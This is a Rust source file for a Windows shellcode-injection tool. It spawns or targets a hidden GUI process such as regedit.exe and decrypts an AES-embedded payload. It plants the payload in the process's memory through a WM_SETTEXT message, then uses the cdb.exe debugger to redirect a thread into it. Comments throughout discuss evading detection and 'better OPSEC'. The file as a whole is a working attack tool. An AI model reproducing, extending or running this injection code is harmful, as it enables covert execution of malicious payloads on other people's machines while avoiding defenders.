// Don't know why using windows_subsystem = "windows" makes the exe more sus....eh i'll comment it out
// #![cfg_attr(not(feature = "interactive"), windows_subsystem = "windows")]
#![allow(dead_code)]
mod cdb;
pub mod embed_shellcode;
pub mod inject;
pub mod message;
pub mod spawn;
pub mod thread_enum;
pub mod window_enum;

use crate::inject::execute_shellcode;
use crate::message::send_message;
use crate::window_enum::{GUIWindow, enum_top_level_windows_proc};
use std::error::Error;
use std::ffi::c_void;

#[cfg(feature = "interactive")]
use std::fs::File;
#[cfg(feature = "interactive")]
use std::io::Read;

use widestring::U16CString;

use crate::embed_shellcode::{AES_CIPHERTEXT, AES_IV, AES_KEY, shellcode_decrypt};
use crate::spawn::start_hidden_process;

#[cfg(feature = "interactive")]
use clap::{Args, Parser, Subcommand};
#[cfg(feature = "interactive")]
use std::path::PathBuf;

use windows::Win32::Foundation::{HWND, LPARAM};
use windows::Win32::System::Threading::Sleep;
use windows::Win32::UI::WindowsAndMessaging::EnumWindows;

//const RAW_DATA: [u8; 8] = [0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC];

#[cfg(feature = "interactive")]
#[derive(Parser, Debug)]
#[command(author, version, about, long_about = None)]
struct Cli {
    #[command(subcommand)]
    command: Command,
}

#[cfg(feature = "interactive")]
#[derive(Subcommand, Debug)]
enum Command {
    /// List available target processes
    List,

    /// Run against a target process
    Run(RunArgs),

    /// Spawn a hidden Window
    Spawn(SpawnArgs),
}

#[cfg(feature = "interactive")]
#[derive(Args, Debug)]
struct RunArgs {
    #[command(flatten)]
    target: Target,

    /// Shellcode file
    #[arg(
        short,
        long,
        value_name = "FILE",
        required_unless_present = "embedded",
        conflicts_with = "embedded"
    )]
    shellcode: Option<PathBuf>,

    /// Path to cdb.exe
    #[arg(short, long, value_name = "FILE")]
    cdb_path: PathBuf,

    /// Use the embedded one
    #[arg(short, long, value_name = "BOOL")]
    embedded: bool,
}

#[cfg(feature = "interactive")]
#[derive(Args, Debug)]
struct SpawnArgs {
    /// Command to execute to spawn Window
    command: String,

    /// Source file
    #[arg(
        short,
        long,
        value_name = "FILE",
        required_unless_present = "embedded",
        conflicts_with = "embedded"
    )]
    shellcode: Option<PathBuf>,
    /// Path to cdb.exe
    #[arg(short, long, value_name = "FILE")]
    cdb_path: PathBuf,

    /// Use the embedded one
    #[arg(short, long, value_name = "BOOL")]
    embedded: bool,
}

#[cfg(feature = "interactive")]
#[derive(Args, Debug)]
#[group(required = true, multiple = false)]
struct Target {
    /// Process ID
    #[arg(short, long)]
    pid: Option<u32>,

    /// Image name (e.g. notepad.exe)
    #[arg(short = 'i', long = "image")]
    image_name: Option<String>,
}

#[derive(Debug, PartialEq)]
enum TargetSel {
    Pid(u32),
    Image(String),
}

enum FindBy<'a> {
    ProcessId(u32),
    ImageName(&'a String),
}

#[cfg(feature = "interactive")]
impl From<Target> for TargetSel {
    fn from(t: Target) -> Self {
        match (t.pid, t.image_name) {
            (Some(pid), None) => TargetSel::Pid(pid),
            (None, Some(name)) => TargetSel::Image(name),
            _ => unreachable!("Only one of --pid / --image can be passed"),
        }
    }
}


// Debug print function Hex Dumps a Given buffer
fn dump_hex_data(buffer: &mut &[u8]) {
    println!();
    for chunk in buffer.chunks(16) {
        // Hex column
        for j in 0..16 {
            match chunk.get(j) {
                Some(b) => print!("{:02X} ", b),
                None => print!("   "),
            }
        }

        print!(" ");

        for &b in chunk {
            let c = if (0x20..=0x7E).contains(&b) {
                b as char
            } else {
                '.'
            };
            print!("{}", c);
        }

        println!();
    }
    println!();
}

fn lookup_process<'a>(window_list: &'a [GUIWindow], find_by: FindBy) -> Option<&'a GUIWindow> {
    window_list
        .iter()
        .find(|window: &&GUIWindow| match &find_by {
            FindBy::ProcessId(id) => window.process_id == *id,
            FindBy::ImageName(image_name) => {
                window.process_name.to_lowercase() == image_name.to_lowercase()
            }
        })
}

unsafe fn get_targets() -> Vec<GUIWindow> {
    let mut windows: Vec<GUIWindow> = Vec::new();

    unsafe {
        let _ = EnumWindows(
            Some(enum_top_level_windows_proc),
            LPARAM(&mut windows as *mut Vec<GUIWindow> as isize),
        );
    }
    windows
}

#[cfg(feature = "interactive")]
fn list_targets() {
    let windows_list: std::vec::IntoIter<GUIWindow> = unsafe { get_targets().into_iter() };
    for window in windows_list {
        println!(
            "Process: {} (PID: {})",
            window.process_name, window.process_id
        );
        println!("WINDOW TITLE: {}", window.window_title);
        println!("-> HWND: {:#08X}", window.hwnd);
        println!("--------------------------------------------------");
    }
}

// Helper function to prevent premature execution before window initialization
fn wait_for_window(pid: u32) -> Result<GUIWindow, Box<dyn Error>> {
    let mut windows_list: Vec<GUIWindow> = unsafe { get_targets() };

    for _ in 0..50 {
        if let Some(window) = lookup_process(&windows_list, FindBy::ProcessId(pid)) {
            return Ok(window.clone());
        }
        unsafe { Sleep(500) };
        windows_list = unsafe { get_targets() };
    }

    Err(format!("no window of PID {pid} showed up").into())
}

// Payload Deliver function
// 1. Uses SendMessage to allocate data on the target process Heap
// 2. Uses a debugger to redirect a thread to the start of the payload
//    This uses cdb.exe by default but other debugger work
fn deliver(
    window: &GUIWindow,
    cdb: U16CString,
    mut shellcode: Vec<u8>,
) -> Result<(), Box<dyn Error>> {

    println!("[+] Embedded payload decrypted: {} bytes", shellcode.len());

    cfg!(debug_assertions);
    dump_hex_data(&mut shellcode.as_slice());

    println!("[+] Delivering payload via WM_SETTEXT...");
    if !send_message(HWND(window.hwnd as *mut c_void), &mut shellcode) {
        return Err("failed to deliver payload to the Edit control".into());
    }

    if !execute_shellcode(window.process_id, &mut shellcode, cdb) {
        return Err("shellcode execution failed".into());
    }

    println!("[+] Execution finished, shellcode run may take some time, grab a red bull");
    Ok(())
}

// Run command
// Targets and already running window, before use run `list`
#[cfg(feature = "interactive")]
fn run(
    target: TargetSel,
    shellcode: Option<&std::path::Path>,
    cdb_path: PathBuf,
    embedded: bool,
) -> Result<(), Box<dyn Error>> {
    let windows_list: Vec<GUIWindow> = unsafe { get_targets() };
    let window: &GUIWindow = match &target {
        TargetSel::Pid(pid) => {
            let Some(window) = lookup_process(&windows_list, FindBy::ProcessId(*pid)) else {
                return Err(format!("no process with PID {pid}").into());
            };
            println!("[DEBUG] Target PID {pid}");
            window
        }
        TargetSel::Image(name) => {
            let Some(window) = lookup_process(&windows_list, FindBy::ImageName(&name.clone()))
            else {
                return Err(format!("no process named {name}").into());
            };
            println!("[DEBUG] Found {name} with PID {}", window.process_id);
            window
        }
    };

    let cdb: U16CString = U16CString::from_os_str(cdb_path.as_os_str()).map_err(
        |e: widestring::error::ContainsNul<u16>| format!("Failed to parse to UTF-16 cdb_path: {e}"),
    )?;

    let mut shellcode_buff: Vec<u8> = Vec::<u8>::new();

    if !embedded && shellcode.is_some() {
        println!("[DEBUG] Shellcode file: {}", shellcode.unwrap().display());

        // Kinda wonky but I was tired and wanted to test
        File::open(shellcode.unwrap())?.read_to_end(shellcode_buff.as_mut())?;

        deliver(window, cdb, shellcode_buff)
    } else {
        println!("[DEBUG] Using embedded shellcode");
        let shellcode_buff: Vec<u8> = shellcode_decrypt(&AES_CIPHERTEXT, &AES_KEY, &AES_IV);

        deliver(window, cdb, shellcode_buff)
    }
}

// Spawn command
// Spawn a hidden window and infers the data directly
#[cfg(feature = "interactive")]
fn spawn(
    command: String,
    shellcode: Option<&std::path::Path>,
    cdb_path: PathBuf,
    embedded: bool,
) -> Result<(), Box<dyn Error>> {
    // Starting hidden process based on give command ex: "regedit.exe"
    let pid =
        start_hidden_process(&command).map_err(|e| format!("failed to start process: {e}"))?;

    let window = wait_for_window(pid)?;
    println!("[+] Window acquired: HWND {:#08X}", window.hwnd);

    let cdb: U16CString = U16CString::from_os_str(cdb_path.as_os_str())
        .map_err(|e| format!("Failed to parse to UTF-16 cdb_path: {e}"))?;

    let mut shellcode_buff: Vec<u8> = Vec::<u8>::new();

    if !embedded && shellcode.is_some() {
        println!("[DEBUG] Shellcode file: {}", shellcode.unwrap().display());

        // wonky stuff again XD
        File::open(shellcode.unwrap())?.read_to_end(shellcode_buff.as_mut())?;

        deliver(&window, cdb, shellcode_buff)
    } else {
        println!("[DEBUG] Using embedded shellcode");
        let shellcode_buff: Vec<u8> = shellcode_decrypt(&AES_CIPHERTEXT, &AES_KEY, &AES_IV);

        deliver(&window, cdb, shellcode_buff)
    }
}
#[cfg(feature = "interactive")]
fn main() -> Result<(), Box<dyn Error>> {
    let cli: Cli = Cli::parse();
    //let windows = unsafe { get_targets() };

    match cli.command {
        Command::List => list_targets(), // Lists all the windows with Edit Control class
        Command::Run(args) => run(
            args.target.into(),
            args.shellcode.as_deref(),
            args.cdb_path,
            args.embedded,
        )?,
        Command::Spawn(args) => spawn(
            args.command,
            args.shellcode.as_deref(),
            args.cdb_path,
            args.embedded,
        )?,
    }
    Ok(())
}

/// NO CLI MODE STARS FROM HERE
/// This section will always use and embedded shellcode as it's better OPSEC
/// This technique should be able to handle even larger payload up to 2GB
#[cfg(not(feature = "interactive"))]
const SPAWN_COMMAND: &str = "regedit.exe";

#[cfg(not(feature = "interactive"))]
const CDB_PATH: &str = r"C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\cdb.exe";

#[cfg(not(feature = "interactive"))]
fn main() -> Result<(), Box<dyn Error>> {

    println!("[*] Spawning hidden process: {SPAWN_COMMAND}");
    let pid =
        start_hidden_process(SPAWN_COMMAND).map_err(|e| format!("failed to start process: {e}"))?;

    println!("[+] Spawned PID {pid}");

    println!("[*] Waiting for its window...");
    let window = wait_for_window(pid)?;

    println!("[+] Window acquired: HWND {:#08X}", window.hwnd);

    let cdb: U16CString = U16CString::from_str(CDB_PATH)
        .map_err(|e| format!("failed to convert cdb path to UTF-16: {e}"))?;

    let shellcode_buff = shellcode_decrypt(&AES_CIPHERTEXT, &AES_KEY, &AES_IV);
    deliver(&window, cdb, shellcode_buff)
}
